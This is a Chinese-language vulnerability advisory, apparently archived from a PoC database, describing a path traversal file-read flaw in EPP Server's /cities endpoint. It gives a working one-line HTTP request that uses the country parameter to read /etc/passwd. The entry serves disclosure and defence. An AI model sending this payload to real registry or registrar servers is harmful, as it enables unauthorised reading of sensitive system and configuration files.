---
title: EPP Server /cities 文件读取漏洞
cve: ''
severity: 高危
type: 文件读取
vendor: ''
product: EPP Server
published: '2026-04-30'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/ZdKYyemE8uL0HmFJ8eEjZd8Z_N7eItB445rLgWYCdREPRMh_COdZPvyXNNZ6GR-qagpUulzPQY_r1gn1s9Om8g
references:
- https://s4e.io/tools/epp-server-local-file-inclusion
- https://hackcompute.com/hacking-epp-servers/
---

# EPP Server /cities 文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ZdKYyemE8uL0HmFJ8eEjZd8Z_N7eItB445rLgWYCdREPRMh_COdZPvyXNNZ6GR-qagpUulzPQY_r1gn1s9Om8g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取
- **影响产品**：EPP Server
- **收录日期**：2026-04-30
- **PoC 状态**：Public

## 描述

EPP Server（Extensible Provisioning Protocol Server）是负责处理域名注册、管理等相关协议的服务器系统，由域名注册局和注册商使用，是互联网域名基础设施的核心组件。EPP Server 提供域名的注册、续费、转移、查询等核心功能，支持多种顶级域名（TLD）的管理。该产品广泛应用于全球各地的域名注册服务机构。EPP Server /cities 接口存在路径遍历漏洞，攻击者可通过 country 参数读取服务器上的任意文件，如 /etc/passwd、配置文件等，造成敏感信息泄露。

## PoC

```http
GET /cities?country=/../../../../../../../../etc/passwd HTTP/1.1
Host:
```

独立文件：[`pocs/2026/2026_epp-server-cities-文件读取漏洞.http`](../../pocs/2026/2026_epp-server-cities-文件读取漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://s4e.io/tools/epp-server-local-file-inclusion
- https://hackcompute.com/hacking-epp-servers/
